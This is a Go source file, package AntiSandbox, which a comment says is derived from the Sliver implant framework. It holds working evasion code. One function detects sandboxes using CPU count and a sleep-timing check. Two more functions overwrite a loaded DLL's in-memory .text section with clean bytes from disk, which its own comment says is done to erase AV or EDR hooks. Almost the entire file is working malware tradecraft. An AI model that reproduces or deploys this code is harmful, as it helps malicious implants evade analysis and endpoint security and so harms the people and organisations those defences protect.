package AntiSandbox

import (
	"runtime"
	"time"
	"golang.org/x/sys/windows"
	"debug/pe"
	"unsafe"
)

func Checksandbox() bool{
	
	if runtime.NumCPU() < 4 {
		return true
	}

	startTime := time.Now()
	time.Sleep(3 * time.Second)
	duration := time.Since(startTime)

	if duration < 2800*time.Millisecond {
		return true
	}
	return false
}
// Derived from Sliver (https://github.com/BishopFox/sliver)
// Modified by hackpatato on 2026.12.25.
// Changes: Removed log.Println statements.

/*
	Sliver Implant Framework
	Copyright (C) 2021  Bishop Fox

	This program is free software: you can redistribute it and/or modify
	it under the terms of the GNU General Public License as published by
	the Free Software Foundation, either version 3 of the License, or
	(at your option) any later version.

	This program is distributed in the hope that it will be useful,
	but WITHOUT ANY WARRANTY; without even the implied warranty of
	MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
	GNU General Public License for more details.

	You should have received a copy of the GNU General Public License
	along with this program.  If not, see <https://www.gnu.org/licenses/>.
*/

// RefreshPE reloads a DLL from disk into the current process
// in an attempt to erase AV or EDR hooks placed at runtime.
func RefreshPE(name string) error {

	f, e := pe.Open(name)
	if e != nil {
		return e
	}

	x := f.Section(".text")
	ddf, e := x.Data()
	if e != nil {
		return e
	}
	return writeGoodBytes(ddf, name, x.VirtualAddress, x.Name, x.VirtualSize)
}

func writeGoodBytes(b []byte, pn string, virtualoffset uint32, secname string, vsize uint32) error {
	t, e := windows.LoadDLL(pn)
	if e != nil {
		return e
	}
	h := t.Handle
	dllBase := uintptr(h)

	dllOffset := uint(dllBase) + uint(virtualoffset)

	var old uint32
	e = windows.VirtualProtect(uintptr(dllOffset), uintptr(vsize), windows.PAGE_EXECUTE_READWRITE, &old)
	if e != nil {
		return e
	}


	for i := 0; i < int(vsize); i++ {
		loc := uintptr(dllOffset + uint(i))
		mem := (*[1]byte)(unsafe.Pointer(loc))
		(*mem)[0] = b[i]
	}


	e = windows.VirtualProtect(uintptr(dllOffset), uintptr(vsize), old, &old)
	if e != nil {
		return e
	}
	return nil
}